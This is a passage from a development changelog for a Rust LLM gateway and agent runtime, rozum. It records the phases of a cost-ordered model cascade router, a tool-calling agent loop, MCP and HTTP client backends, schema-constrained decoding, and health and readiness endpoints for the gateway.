`ROZUM_CASCADE_<NAME>` for `model: "cascade:<name>"`. `parse_cascade_model` routes the model string;
`Location` gained serde. `src/cascade/spec.rs` + the `build_cascade_backend` hook in `src/main.rs`;
6 new tests. 241/0.

Follow-ups: an Anthropic-native remote tier (v1 is OpenAI-compatible only), a `rozum.toml [cascade]`
schema (v1 is env JSON), and the **live P9 feed** — feeding per-request `ConcurrencySample`s and
applying per-model `set_limit`, which first needs reconciling the AIMD controller with the existing
circuit breaker (both move the admission `limit`).

## cascade — Phase 9: adaptive per-model concurrency (the cascade-router is complete)
Completed: 2026-06-15

The right concurrency level is **different for every model and can't be assumed** — a small local
takes more concurrent prefills than a big one; a generous remote more than a metered one. So
`cascade-p9-adaptive-concurrency` *measures* it. `AdaptiveConcurrency` is a per-model **AIMD**
controller (the TCP congestion-control idea, applied to request admission): probe the limit up by one
after a run of healthy requests (additive increase), and the moment the model shows load —
multiplicatively back off. It starts serial and opens each model up only as evidence accumulates,
oscillating around the demonstrated sweet spot.

`ConcurrencySample { overload, headroom, latency_ratio, ok }` carries exactly the signals the user
called for: a load failure (429 / quota / OOM), thin local resource headroom (back off *before* the
OOM, not after), a latency cliff, and **answer quality as a function of concurrency** (a failed
answer counts as red only *above* the floor — at serial it isn't a concurrency problem). `record(model,
sample)` returns the new target; a caller pushes it onto the already-resizable
`AdmissionScheduler::set_limit` (the actuator that existed since the circuit-breaker work).

It composes with the Phase-6 residency lanes for free — the effective live width of a model is
`min(adaptive limit, lane residency share)`, two independent gates already in the pipeline. Live
feeding (classify each request's `FailReason` / resource snapshot / exec-feedback into a sample and
apply per model) lands with the gateway request-surface wiring.

`src/concurrency.rs`; 6 new tests. 235/0.

**This closes the Cascade Router** (`docs/specs/cascade-router.md`): all 9 phases shipped — frugal
cheapest-first routing, transient health/availability, self-signal + the uncertainty affordance, an
L2 judge, a difficulty classifier, parallel residency lanes, a learned/persisted stats store with the
`Learned` start-tier, execution-feedback escalation, and now adaptive per-model concurrency.

## cascade — Phase 8: execution-feedback escalation (agent loop)
Completed: 2026-06-15

The agent loop can now escalate the **backend itself** on the most reliable quality signal there is
— whether the model's tool calls actually *worked* (`cascade-p8-exec-feedback`). A judge guesses; a
`ToolError` is ground truth that the answer was wrong. This can't drive the bare per-response cascade
(the response returns before the tools run), so it lives at the agent level.

`run_agent_escalating(tiers, system, user, tools, budget, policy)` drives a **cost-ordered list of
backends**: when the current model keeps producing failing tool calls, the next tier takes over,
inheriting the full transcript — errors included — so the stronger model sees exactly what went wrong
and fixes it. `ExecFeedbackPolicy { escalate_after_error_steps }` (default 2): that many
**consecutive** all-errored steps escalates; any progress (a call that works, or a final answer)
resets the counter. `tiers[0]` is the cheapest; one backend = plain `run_agent` (now a one-line
wrapper that never escalates, so all prior behavior is unchanged).

`ToolInvocation` gained `tier` (which cost-tier produced the call); `AgentOutcome` gained `final_tier`
and `tool_error_rate_by_tier() -> {tier: (errors, total)}` — the bridge a caller maps tier→model to
feed the Phase-7 learned stats with the per-model, per-task-class tool-error rate.

`src/agent.rs`; 3 new tests (escalate-on-persistent-errors, no-escalation-on-recovery,
single-backend-stays-tier-0). 229/0.

## cascade — Phase 7: learned stats store → the Learned start-tier
Completed: 2026-06-15

The cascade now **learns from its own history** and **carries it across restarts**
(`cascade-p7-learned`). Every model attempt is recorded per `(task-class, model)`; the first thing
that data buys is the `Learned` routing strategy — start at the cheapest tier that has *demonstrably*
been good enough for this class, instead of always re-discovering at tier 0 that the cheap model
escalates on hard prompts.

`TaskClass` = `{Freeform, Structured, ToolUse} × {Easy, Medium, Hard}` (shape from the request,
difficulty bucketed from the classifier score). `AttemptRecord` per attempt: accepted/escalated,
latency, tokens, judge-score, `FailReason` — **plus the concurrency level and a `ResourceSnapshot`**
(local mem/CPU headroom; remote rate-limit/latency reaction) so quality/latency/failures are
attributable to the concurrency they happened at, which is the curve the Phase-9 adaptive controller
will consume. `StatsStore` is an append-only JSONL log (the `memory_store` pattern) replayed on open,
with in-memory aggregates (EWMA latency/score, accept-rate) per `(task-class, model)`.

`RoutingStrategy::Learned`: `start_index` enters at the cheapest tier whose historical accept-rate
clears `learned_accept_threshold` (0.6) with at least `learned_min_attempts` (5) of evidence,
falling back to `ClassifyThenStart` when the evidence is thin. The cascade records every attempt when
`config.stats` is set (opt-in; default off, so all prior paths are unchanged).

`FailReason` gained `Serialize`/`Deserialize` for the log. `src/cascade/stats.rs`; 8 new tests (5
unit, 3 e2e). 226/0. Deferred within the learned track (non-blocking): adaptive judge thresholds and
health-pattern persistence feeding the backoff.

## cascade — Phase 6: parallel residency lanes
Completed: 2026-06-15

The cascade now **parallelizes by difficulty without blocking** (`cascade-p6-scheduler`). Concurrent
requests already ran as independent futures; what they must not do is contend for the same scarce
local memory. A simple request on the small fast model must never be stuck behind a complex request
on the big one, and remote (HTTP) requests should parallelize freely.

A **lane** is a residency group. `Lane { Pool(name), Free }` per `ModelCard`; `Lane::default_for`
puts every local in one shared `"local"` pool (one GPU, mutually exclusive) and every remote in
`Free`. `LaneSet` holds one semaphore per pool. The cascade `enter`s a model's lane before each
attempt and holds the permit **only for that attempt** (freed on escalation), so co-residents
serialize (single-resident = 1 slot) while a request in a *different* lane — or any remote — runs in
parallel. Multi-resident (co-residency / multi-GPU) is the same code with `residency_slots[pool] > 1`.

The scheduler sits **above** per-backend admission (`concurrency::admit_wrap`): it owns lane
assignment and delegates within-lane concurrency to the backend. The default (one 1-slot local pool)
is safe on a single-GPU box and leaves every existing single-request path unchanged.

`src/cascade/scheduler.rs`; 6 new tests (5 `LaneSet` unit incl. distinct-pools-parallel,
same-pool-serialize-then-free, multi-resident slots; 1 e2e where a simple + a hard request on
distinct lanes meet at a shared barrier — proving they ran concurrently). 218/0.

## cascade — Phase 5: difficulty classifier → ClassifyThenStart
Completed: 2026-06-15

The cascade can now **start partway up** instead of always at the cheapest tier
(`cascade-p5-classifier`). `AlwaysCheapest` wastes a round-trip on every obviously hard request
(long code, formal reasoning) that the cheap tier will predictably punt. `ClassifyThenStart` scores
the request's difficulty once, up front, and enters the cascade at a proportional tier.

`Classifier` trait (`difficulty(req) -> 0.0..1.0`) + `HeuristicClassifier` — a free, deterministic
score over surface features: prompt length, code markers (```` ``` ````, `fn `, `def `, …), math/
reasoning cues (`prove`, `integral`, …), multi-step asks (`step by step`, `refactor`, `analyze`, …),
the number of offered tools, and conversation depth. It reads **only the user/assistant turns**, so a
big system prompt never inflates the score.

`RoutingStrategy { AlwaysCheapest (default), ClassifyThenStart }` on `CascadeConfig`; `start_index`
maps difficulty onto `0..n-1` (round to nearest). The candidate order is **start-and-up** (the
natural escalation path) then the **cheaper tiers below as availability fallbacks**
(`(start..n).chain((0..start).rev())`), so a parked entry tier still degrades to something rather than
failing. Classification moves only the *entry point*, never the ceiling — escalation works unchanged
from there, and `AlwaysCheapest` reproduces the old order byte-for-byte (all Phase 1–4 tests stay
green). Opt-in (default `AlwaysCheapest`, classifier `None` → the built-in heuristic).

`src/cascade/classifier.rs`; 9 new tests (6 heuristic scoring, 3 e2e: trivial→cheapest,
hard→skip-cheap, hard-prompt-with-entry-down→fall-back-below). 212/0.

## cascade — Phase 4: the L2 judge (pluggable: heuristic or model)
Completed: 2026-06-15
Adds the L2 judge to the Cascade Router (`cascade-p4-judge`), consulted **only when L0/L1 are
inconclusive** (a free-form answer with no structural requirement and no self-signal), so most
requests are still settled by the free checks. A pluggable `Judge` trait (`async score(req, answer)
-> 0..1`); below the configured `threshold` → escalate. Two implementations: `HeuristicJudge` (free,
deterministic — an empty answer or an explicit non-answer like "I don't know" scores low) and
`ModelJudge` (a small model rates the answer 0–10, parsed and normalized; a judge error yields a
neutral 0.5 so a flaky judge never blocks the cascade). `pipeline_verdict` now returns
`Option<Verdict>` — `None` (all inconclusive) routes to the async judge if configured, else accepts.
Opt-in (default no judge). `src/cascade/judge.rs`; 5 new tests. 203/0.

Also noted (sprint `cascade-p8-exec-feedback`, a user idea): the most reliable quality signal is
**execution feedback** — whether the model's tool calls actually *worked*. The agent runtime already
records it (`AgentOutcome.operations[].output: Result`), so a later phase lets `run_agent` over a
cascade escalate when tool calls keep failing, and feeds the tool-error rate into the learned stats.
The bare per-response cascade can't see it (the answer returns before tools run), so it lives at the
agent level. Spec updated (`docs/specs/cascade-router.md`).

## cascade — Phase 3: self-signal escalation + the "admit uncertainty" affordance
Completed: 2026-06-15
The cheap model can now **defer instead of guessing** (`cascade-p3-self-signal`). Rather than guessing
whether a model "sounds unsure", we give it the skill: an `EscalationAffordance` injects a system-prompt
instruction into every non-top tier — *"if you are not confident, do not guess; reply `[[ESCALATE:
reason]]` and a stronger model takes over — admitting it beats being confidently wrong"* — and L1
`SelfSignalCheck` escalates on that marker, on an `escalate`/`consult_stronger` tool call, or on an
opt-in refusal pattern (off by default; we rely on the taught signal, not heuristics). The marker is
stripped from any fallback answer so it never leaks to the client. `escalation_tools()` exposes
`consult_stronger` as a `ToolSource` for agent mode (composes with `run_agent` / `MultiToolSource`). The
default cascade pipeline is now `[L0 structural, L1 self-signal]` with the affordance on; the top tier
gets no affordance (nothing above it). 7 new tests (marker / tool / refusal detection, affordance
injection, marker strip, tool ack; e2e: marker → escalate to the strong model, marker stripped from a
fallback). 198/0.

## cascade — Phase 2: transient availability/health-aware routing
Completed: 2026-06-15
Makes the Cascade Router **resilient** (`cascade-p2-health`): a model's availability is transient — a
remote hits its quota / gets rate-limited / goes down / the network drops, a big local OOMs — so it's
tracked as live runtime health and the cascade routes around a model that's failing *right now* to the
best **available** alternative, recovering automatically.
- `HealthRegistry` (`src/cascade/health.rs`): per-model `HealthState {Healthy, Degraded(half-open),
  Unavailable}` + `FailReason {RateLimited, QuotaExhausted, Down, Network, OutOfMemory, Unknown}`.
  `classify(err)` maps a backend error string to a reason; `record_failure` parks the model with an
  exponential-backoff + jitter cooldown (longer for quota, short for rate-limit); `is_available` goes
  half-open once the cooldown elapses (one probe); `record_success` → Healthy.
- The cascade loop now **skips models in cooldown** (best-available routing, which may be sideways or
  *down* — a failing remote → a local, a big-local OOM → the smaller model's best-so-far), classifies
  an attempt error → parks the model, and a `Network` failure parks **every** `Location::Remote` model
  at once (the internet is gone). Graceful degradation: return the best usable answer, hard-fail only
  when nothing is available or usable. `ModelCard` gained `location: Local | Remote`.
- 6 new tests: error classification, park → half-open → recover, backoff; and deterministic e2e —
  a parked model is skipped on the next request, a remote network failure parks all remotes and
  degrades to local, a big-local OOM falls back to the smaller model. 191/0.

## cascade — frugal/escalation model routing, Phase 1 (the deterministic core)
Completed: 2026-06-15
First phase of the Cascade Router (`cascade-router`; spec `docs/specs/cascade-router.md`): a
`CascadeBackend: ChatBackend` (`src/cascade/`) that arbitrates over a caller-supplied, cost-ordered
list of models — try the cheapest first, escalate only when the cheap answer isn't good enough, stop
at the first acceptable. Cheaper than a single frontier call on average (the opposite of a parallel
ensemble). Phase 1 is the deterministic, model-free core:
- `ModelCard {id, backend, tier}` + `CascadeConfig {models, acceptance, budget}`; one model → live
  passthrough (no arbitration).
- The loop: drain each attempt to a `TurnOutcome`, run the acceptance pipeline, `Accept` →
  short-circuit and replay that model's output, `Escalate` → next tier, errored attempt skipped;
  budget (`max_escalations` / `wall_time`) or list exhaustion → the best usable answer so far, only a
  hard error if no model produced one.
- L0 `StructuralCheck` (reusing the `constrain` engine): a backend error escalates; a
  `response_format` schema or tool-call args that don't conform escalate; free-form text is
  inconclusive (→ accept). `AcceptanceCheck` trait + `Verdict {Accept, Escalate, Inconclusive}` +
  `pipeline_verdict` (first decisive check wins; all-inconclusive → Accept).
- 7 model-free e2e tests (escalate-on-structural-fail → strong wins; accept-cheap skips strong;
  passthrough; error-escalate; budget → best-so-far; free-form → cheapest; all-error → error). 185/0.
Next phases (sprint): availability/health-aware routing, self-signal+escalate-tool, cheap judge,
difficulty classifier, parallel lanes, learned stats. (Gateway request-surface wiring deferred.)

## kernels — extract the GatedDeltaNet Metal kernel into a standalone .metal (L4)
Completed: 2026-06-15
Factored the GatedDeltaNet fused delta-rule scan kernel's MSL source out of the inline raw string in
the fork's `models/gated_delta.rs` into a **hardware-only** module
(`mlx-lm/src/kernels/gated_delta_step.metal` + `kernels/mod.rs` exposing it via `include_str!` as
`GATED_DELTA_SOURCE`). The kernel math now lives once, as an actual `.metal` source with its I/O
contract documented; the engine *binding* (`MetalKernel::new` buffer wiring, dispatch, eval control)
stays with the model leaf. So a future Metal engine (a candle-metal path, mistralrs-metal) can bind the
same `.metal` instead of re-deriving the recurrence — the last piece of the durable-layer split (L4).
Pure move — kernel output is byte-identical: the fork's `gated_delta_kernel_matches_ops` (kernel vs ops
reference) and `gated_delta_matches_python` still pass (4/4), and rozum's full suite is green against
the bumped fork rev `838a39ab`. 178/0.

## sampler — shared engine-agnostic token sampler (extract-shared-sampler, L2)
Completed: 2026-06-15
The sampler (repeat-penalty → temperature → top-k → top-p → categorical) now lives in one
engine-agnostic module (`src/sampler.rs`, L2 of the durable-layer split), defined over a plain
`&[f32]` logit slice + an `impl Rng` so every leaf can materialize its final-position logits and call
it instead of re-implementing sampling. `SamplerConfig::from_params`, `seeded_rng(seed)`,
`repeat_window`, `sample(logits, cfg, recent, rng)`; 6 deterministic unit tests.
- **GGUF migrated to it** (`gguf.rs`): its ad-hoc temperature+softmax with a buggy *global-static* LCG
  is gone, replaced by the shared sampler — so GGUF now honors `top_k` / `top_p` / `repeat_penalty` /
  `seed` (which it silently ignored before) and shares one definition. Compile-verified
  `--features gguf`.
- The MLX hot path keeps its on-device `sample_with` (the byte-exact oracle tests pin it); the shared
  module is the canonical CPU definition it mirrors, available to any CPU leaf — the per-token GPU→CPU
  copy of one vocab vector is negligible for op-launch-bound decode. 178/0.

## agent — `MultiToolSource` combinator: compose the local-agent toolkit
Completed: 2026-06-15
`run_agent` takes a single `ToolSource`, but an app wants several at once — the built-in tools
(`tool-routing`), the memory store (`memory-store`), a retrieval index (`rag-lite`), and its own
domain tools. `MultiToolSource` composes them into one: the union of their tools (first-added wins on a
name clash) with each call routed to the source that declares it. Builder API
(`MultiToolSource::new().with(a).with(b)`). Unit-tested (union + clash precedence + routing + unknown
→ `ToolError`). This is the capstone that ties the recent local-agent toolkit together. 172/0.

Also marked `ui-streaming-ws-tui` **not-applicable**: after the meeting-room pivot there's no
`ChatEvent` token stream feeding the web/TUI — external agents submit *complete* messages via the
atomic MCP `meeting.submit`, and the web bridge broadcasts complete transcript entries. The live
responding-indicator already covers "who's typing".

## agent — lexical retrieval (rag-lite): search a local corpus
Completed: 2026-06-15
A lightweight local retrieval layer (`src/rag_lite.rs`, `rag-lite`): index small text documents and
pull the top-K most relevant to a query. v1 is **lexical** — a `LexicalIndex` implementing **BM25**
(`add(id, text)` + `search(query, k) -> Vec<Hit>`), pure Rust, no model/network, fully deterministic.
A `Retriever` trait keeps the retrieval API stable so an **embedding** backend can be dropped in later
(the configurable backend the brief asks for) without touching callers. Exposed to the reference agent
runtime as a `search_documents` tool (`retrieval_tools(Arc<dyn Retriever>)`), so a small local agent
can ground answers in a local corpus. Unit-tested (BM25 ranks the relevant doc first; no-match / empty
index / `k=0` are safe; idf; the tool). Pairs with `memory-store` (exact key) and `tool-routing` as the
local-agent toolkit. 171/0.

## agent — local memory store (memory-store): durable remember/recall
Completed: 2026-06-15
An append-only local memory (`src/memory_store.rs`, `memory-store`): a key→value JSONL log with
retrieval by exact key. `MemoryStore::{open, in_memory, set, get, all, keys}` — `get` is
last-write-wins, `all` returns the full per-key history, appends never rewrite earlier records, and
`open` replays the JSONL into the index so memory survives restarts. Exposed to the reference agent
runtime as `remember(key, value)` / `recall(key)` tools (`memory_tools(Arc<MemoryStore>)`), so a small
local agent has durable memory across turns and sessions. Deliberately exact-key only — no
embeddings/ranking (that's `rag-lite`). Unit-tested (append-only history, disk persistence + replay,
the tools incl. missing-key → `found:false`). 168/0.

## agent — built-in tools registry (tool-routing)
Completed: 2026-06-15
A small registry of safe, read-only built-in tools (`src/builtin_tools.rs`, `tool-routing`) exposed as
a `CallbackToolSource`, so the reference agent runtime lets a model select them with zero app wiring:
- `echo(text)` — round-trips text (handy for exercising the tool loop).
- `current_time()` — UTC unix timestamp + ISO-8601.
- `list_models()` — the recommended catalog (`models::RECOMMENDED`) + the locally-installed models
  (`scan_all_installed`), so an agent can introspect what it can run.
Side-effect-free (no filesystem/network writes); file lookup deliberately omitted (security). Composes
with an app's own domain tools. Unit-tested (registry shape + each tool's dispatch, including the
missing-arg `ToolError`). 165/0.

## docs — model reference specs (engine-independent): implement a new leaf from fact
Completed: 2026-06-15
Captured the model *knowledge* we reverse-engineered porting each family into the native MLX runtime,
as engine-independent reference docs in `docs/specs/model-reference/` — so a new leaf (a different
tensor library, a CUDA path) implements from fact instead of re-deriving from a checkpoint, which is
where the real time went (`extract-model-reference-specs`, L3 of the durable-layer split).
- `README.md` — the cross-cutting checkpoint conventions: the AFQ `.weight→.inner.weight` /
  `.bias→.inner.bias` load-time remap (detected by a sibling `.scales`), the RMSNorm `+1` convention
  (who uses it — Gemma 3 + Qwen3.6, NOT Qwen3/Qwen2/Llama — and computed in f32), tied-embedding
  detection by key presence, the safetensors stale-shard-index fallback, the multimodal `text_config`
  unwrap (`language_model.` prefix + skip vision), and the MLX↔PyTorch row-order caveat.
- One file per family: `qwen3` (per-head q/k norm, SwitchGLU MoE), `qwen36-hybrid` (the
  GatedDeltaNet f32 delta-scan, heterogeneous per-layer cache, +1-at-load, the 8-bit router/shared-gate
  outside `nn::quantize`), `llama-family` (the Phi-3 fused-projection split at load, Mistral's optional
  `head_dim` + list chat-template, SmolLM bf16), `qwen2` (the QKV-bias quirk), `gemma3` (four norms,
  `query_pre_attn_scalar` scale, sliding-window local/global, linear RoPE scaling, and the
  multimodal-wrapper config-defaults table for 4B/12B/27B).
Grounded in the fork's `models/*.rs`; linked from `mlx-native-runtime.md`. Docs only — no code change.

## structured output — `response_format: json_schema` constrains the whole reply
Completed: 2026-06-15
Exposes the `constrain.rs` engine as **non-tool structured output**: a client asks for a JSON shape and
the native MLX backend guarantees the entire response parses + conforms (`structured-output`). The
gateway parses OpenAI `response_format` (`{"type":"json_object"}` → any object;
`{"type":"json_schema","json_schema":{"schema":…}}` → that schema; `text`/absent → free) onto a new
`SamplingParams.response_schema`, which flows to the backend with the rest of sampling (zero new
threading).
- **Generalized the constrained decode** rather than duplicating it: the masked B=1 loop is now generic
  over a `ConstraintDriver`. `ToolConstraint` (the existing tool path, waits for `<tool_call>`) and the
  new `ResponseConstraint` (constrains the WHOLE output to a fixed schema from the first token, releases
  on completion) both drive the same loop on both dense and hybrid arches.
- **Always honored** when a `response_schema` is present — unlike the tool constraint it is NOT gated by
  `ROZUM_MLX_CONSTRAIN`, because it's an explicit client correctness request, not an opt-in reliability
  tweak.
- Validated: a gateway parse unit test (`response_format_parsing`) and an e2e
  (`mlx_response_format_json_schema`, Qwen3-4B): "Return the city Paris and its country as JSON" →
  `{"city":"Paris","country":"France"}` — pure, schema-conforming JSON constrained from token 0. 161/0.

## backends — Anthropic Messages HTTP client backend (+ OpenAI client API-key auth)
Completed: 2026-06-15
Adds the client side of the Anthropic dialect so rozum can call a remote Anthropic (or
Anthropic-compatible) model as a `ChatBackend` — the mirror of the gateway's server-side Anthropic
support, and the path for **frontier-model escalation/fallback** when a local model can't handle a
task (`integration.md`). `src/anthropic_http.rs`:
- `messages_to_anthropic` folds system turns into the top-level `system` and carries tool-results as
  user-role `tool_result` blocks (the Anthropic wire shape).
- `POST /v1/messages` with `x-api-key` + `anthropic-version`, `stream: true`, `tools` as
  `{name, description, input_schema}`.
- Parses the Anthropic SSE — `content_block_start`/`_delta`/`_stop` (text + `tool_use` blocks, via an
  index→tool-id map) and `message_delta`/`message_stop` — into `ChatEvent`s, mapping `stop_reason`
  (`tool_use`→ToolUse, `max_tokens`→MaxTokens, else EndTurn). Unit-tested (text stream, tool_use
  block, message conversion).
- **OpenAI client** (`openai_http.rs`) gained `with_api_key` (Bearer) so it works against
  authenticated remotes (OpenAI/OpenRouter), not just local servers — closing
  `openai-http-client-backend` too. 160/0.

Both client backends speak the `ChatBackend` SPI, so they plug into the orchestrator and the reference
agent runtime exactly like the in-process backends.

## agent — MCP-client ToolSource adapter (the runtime can use external MCP tools)
Completed: 2026-06-15
Adds the second `ToolSource` adapter to the reference agent runtime: `McpToolSource`, backed by an
external MCP server over `rmcp`. `connect_stdio(program, args)` spawns the server (stdio child
process), runs the MCP handshake, and caches its `list_tools`; `dispatch` forwards each call as
`tools/call` and flattens the `CallToolResult` (preferring structured content, else the text parts).
So `run_agent` can now drive a model against tools served by any MCP server, not just in-process
callbacks — the same loop, a different tool backend. Completes `rozum-agent-runtime`.
- Added the `transport-child-process` rmcp feature (for the stdio transport).
- `McpToolSource::from_service` wraps any already-connected client service, which the test uses over
  an in-memory duplex: a minimal `#[tool]` MCP server exposing `add` → `list_tools` surfaces it →
  `dispatch("add", {a:3,b:5})` returns `{sum:8}`. Plus model-free unit tests for the two conversions
  (`Tool`→`ToolDef`, `CallToolResult`→`Value`). 157/0.
- Remaining nearby: `rozum-embed` (P2), the stable public crate over `run_agent` + the adapters.

## agent — reference agent runtime (Contracts 2–3): the tool loop, in Rust
Completed: 2026-06-15
A Rust reference implementation of the agentic loop (`rozum-agent-runtime`, P0b), in `src/agent.rs`.
Dual purpose: it powers the in-process embedded mode (small local model, no network) and is the
executable spec the scalascript agent SDK mirrors. It speaks only the `ChatBackend` SPI, so it runs
against any backend (native MLX, GGUF, a remote HTTP client backend). Completes the P0b contract
trio (Contract 1 gateway ✓, the tool contract ✓, now the agent loop).
- **Contract 3 — Tool** (`ToolSource` trait): `fn tools() -> Vec<ToolDef>` (the schemas advertised to
  the model) + `async fn dispatch(name, args) -> Result<Value, ToolError>`. `CallbackToolSource` is
  the direct in-process adapter — register `(ToolDef, handler)` pairs; a `ToolError` is a recoverable
  message handed back to the model as the tool result so it can self-correct.
- **Contract 2 — the loop** (`run_agent(backend, system, user, tools, budget) -> AgentOutcome`):
  `[system, user] → model → (tool calls → dispatch → append results)* → final text`, bounded by
  `Budget {max_steps, max_tokens, wall_time, temperature}` (temperature 0 by default for reproducible
  runs). `AgentOutcome` carries `{text, stop, steps, operations, transcript}` — the full audit trail
  of executed side effects + the conversation. `AgentStop ∈ {Done, BudgetSteps, BudgetTime, Error}`.
- **Validated model-free** (a scripted `MockBackend`): the full tool loop with the result fed back on
  the next step, the budget capping a runaway tool-calling loop, and recovery from both an
  unknown-tool call and a handler validation error (the `ToolError` reaches the model). **And e2e
  against native MLX** (`agent_loop_real_backend`, Qwen3-4B): the model calls `add(3,5)`, gets
  `{sum:8}`, and answers "The result of 3 + 5 is 8." — with `ROZUM_MLX_CONSTRAIN` guaranteeing the
  args are valid. 154/0.
- **Follow-up**: an MCP-client `ToolSource` adapter (over `rmcp`) so the runtime can use tools from an
  external MCP server (the trait is ready), and the `rozum-embed` public crate.

## gateway — distributed readiness: /health + /ready + graceful shutdown (run rozum as a service)
Completed: 2026-06-15
Makes the gateway safe to run as N identical instances behind a load balancer with zero-downtime
rolling deploys (`rozum-distributed-readiness`, P0b/P1). Spec: `docs/specs/distributed-readiness.md`.
- **`GET /health`** (liveness — 200 while the process serves HTTP, never touches the model) and
  **`GET /ready`** (readiness — 200 when servable, 503 while draining; body `{ready, loaded,
  shutting_down, model}`). The split is the standard one: health → restart decisions, ready → routing
  decisions. A transient model **swap**-drain (`/control/switch`) does NOT flip readiness — those
  requests park for the brief swap and still succeed, so the instance stays in rotation; only a
  shutdown (or an unloaded `--dedicated` model that can't rebuild) reads not-ready.
- **Graceful shutdown** on SIGTERM/SIGINT via `axum::serve(...).with_graceful_shutdown(...)`: flip the
  instance to not-ready and reject new chats (`enter()` returns 503 `shutting_down` instead of
  parking), wait `ROZUM_SHUTDOWN_GRACE_SECS` (default 3) so the LB deregisters, then axum stops
  accepting and drains the in-flight streams to completion before exit. Rolling deploys bleed an old
  instance out cleanly while new ones absorb traffic.
- **Stateless** is now documented as a property: the prefix-KV cache is a per-instance latency
  optimization, not session affinity — any instance serves any request, so no sticky sessions are
  needed (round-robin / least-connections is fine).
- Tests: `readiness_reflects_servability`, `shutdown_flips_readiness`,
  `enter_rejects_new_chats_while_shutting_down` (no leaked `generating` token). 149/0. Follow-ups
  (noted): a multi-model pool/router and cross-instance admission coordination.

## gateway — tool contract (Contract-1) hardened + documented; `tool_choice` honored
Completed: 2026-06-15
The HTTP tool surface the scalascript agent SDK builds against (`rozum-gateway-tool-contract`, P0b) is
now a stable, documented, conformance-tested contract. The tool-use machinery mostly existed
(`tools` → `tool_calls`/`finish_reason`/SSE deltas across `/v1/chat/completions`, `/v1/messages`,
`/v1/responses`); the one real gap was `tool_choice` — parsed nowhere, silently ignored.
- **`tool_choice` now parsed + honored** on all three routes, normalized across dialects into
  `ToolChoice::{Auto, None, Required, Named}` (OpenAI string/object, Responses flat `{type,name}`,
  Anthropic `{type: auto|any|none|tool}`). Honored by transforming the tool set the backend sees — no
  SPI change: `none` empties the tools (text-only), `named` restricts to that one tool, `auto` passes
  through. `required` is accepted but best-effort (the model isn't *forced* to start a call) and
  documented as such rather than silently dropped.
- **Documented** as a stable contract in `docs/specs/api-gateway.md` — a Tool-use/Contract-1 section
  with the `tool_choice` cross-dialect table, the non-streaming + streaming response shapes, the
  `finish_reason`/`stop_reason` mapping, and the `ROZUM_MLX_CONSTRAIN` arg-reliability note (the
  constrained decoding is transparent to the contract — the SDK just gets conformant `arguments`).
- **Conformance tests** (model-free, mock streams): `tool_choice` parsing per dialect +
  `apply_tool_choice` semantics, and the actual tool-call response JSON for both dialects
  (`oai_collect_tool_call_shape`: `tool_calls[].{id,type,function}` + `finish_reason:"tool_calls"`;
  `anthropic_collect_tool_use_shape`: `tool_use` block + `stop_reason:"tool_use"`). 146/0.

## mlx-native — constrained tool decoding reaches Qwen3.6 (hybrid path + XML tool format)
Completed: 2026-06-15
The constrained-decoding v1 only covered dense arches and the JSON Hermes tool format — so it didn't
actually help the user's primary model: Qwen3.6 is a **hybrid** (GatedDeltaNet) arch AND it emits tool
calls as **XML**, not JSON. Both gaps are now closed.
- **Hybrid path**: extracted the masked decode into a generic `constrained_decode_loop<C>` and added
  `run_constrained_hybrid` over the heterogeneous `LayerCache` (mirror of the dense
  `run_constrained_dense`). `should_constrain` now routes both dense and hybrid arches.
- **XML tool format**: Qwen3.6 emits `<function=NAME><parameter=KEY>\nVALUE\n</parameter>…</function>`
  rather than `{"name":…,"arguments":…}`. Added an XML prefix-acceptor (`xml_prefix`) and a unified
  `Constraint::{Json, Xml}` enum; the decode loop picks the format from the first body char after
  `<tool_call>` (`{` → JSON, `<` → XML) and constrains accordingly — `NAME` ∈ tool names, `KEY` ∈ the
  tool's properties (no dupes, all required before `</function>`), `enum` `VALUE`s restricted to their
  literals. 3 new model-free unit tests.
- **Validated on the real model** (`mlx_constrained_tool_call_hybrid`, Qwen3.6-35B-A3B): the prompt
  asks for "celsius" but the schema enum is `["kelvin","rankine"]` → output
  `{"location":"Paris","unit":"kelvin"}`, i.e. the mask bit on the hybrid XML path exactly as on the
  dense JSON path. The discovery that surfaced this (the dense JSON e2e passed but the hybrid one came
  back `unit:"celsius"`) is itself why each addition is run, not assumed. 141/0.

## mlx-native — constrained tool-argument decoding (small models can't emit an invalid tool call)
Completed: 2026-06-15
Tool-use was post-hoc: render `tools` into the prompt, generate freely, then parse
`<tool_call>{json}</tool_call>` after the fact — so a small model could emit malformed JSON, a
hallucinated key, a wrong type, or a missing required arg, and the parse would fail or yield garbage.
Now, behind `ROZUM_MLX_CONSTRAIN`, the sampler is **masked to the tool's JSON schema during decode**,
so the arguments object physically cannot violate it. v1 of `structured-output-for-tools`; spec at
`docs/specs/constrained-tool-decoding.md`.

- **Engine** (`src/constrain.rs`, pure Rust, no MLX): a JSON-Schema subset compiles to an incremental
  **prefix acceptor** — `Schema::prefix(s)` returns Complete / Partial / Invalid for the partial JSON
  so far. Subset: object (properties + required, keys restricted to declared props), string (+`enum`/
  `const`), integer, number, boolean, array-of-scalar, nested object; anything it can't model relaxes
  to generic well-formed JSON (it never over-rejects). It's stateless — re-validates the whole suffix
  each step (args are short), which also lets the caller swap the schema mid-stream for free. 6
  model-free unit tests cover required keys, enums, types, completion, and the relax path.
- **Sampler mask** (`mlx_native_backend.rs`): a B=1 dense decode loop (`run_constrained_dense`) that,
  once the model opens a `<tool_call>{`, keeps only the top-K candidate tokens whose decoded piece
  leaves the JSON a valid prefix (widen 256→4096→full vocab, argmax fallback), forbids the rest (−∞),
  then runs the existing `sample_with` among the allowed (temp/top-p/top-k/penalty still apply). The
  Hermes envelope `{"name": <enum tool names>, "arguments": <schema>}` is enforced; `arguments`
  resolves to the chosen tool's schema as soon as the `name` literal is read; the constraint releases
  when the object closes. Covers every dense arch (Qwen3/Qwen2/Llama/Gemma 3) via `dense_forward`.
- **OFF by default** → the free-decode + post-hoc-parse path is byte-identical; constrained jobs are
  also kept out of the batched path (they need the B=1 masked loop).
- **Validated** with a discriminating e2e (`mlx_constrained_tool_call_conforms`, Qwen3-4B): the prompt
  asks for "celsius" but the schema's `unit` enum is `["kelvin","rankine"]` — the output is
  `{"location":"Paris","unit":"kelvin"}`, i.e. the mask redirected the model off its *preferred but
  invalid* token onto a legal enum literal. Proves the constraint actually bites, not that the model
  happened to comply. 138/0.

Follow-ups (BACKLOG): hybrid Qwen3.6 constrained decode (v1 is dense; hybrid falls back to post-hoc),
full JSON-Schema (`oneOf`/`$ref`/patterns), and a general `response_format: json_schema` request field
reusing the same engine.

## mlx-native — the bigger Gemma 3 sizes load (4B/12B/27B multimodal wrapper) + catalog mid-tier
Completed: 2026-06-15
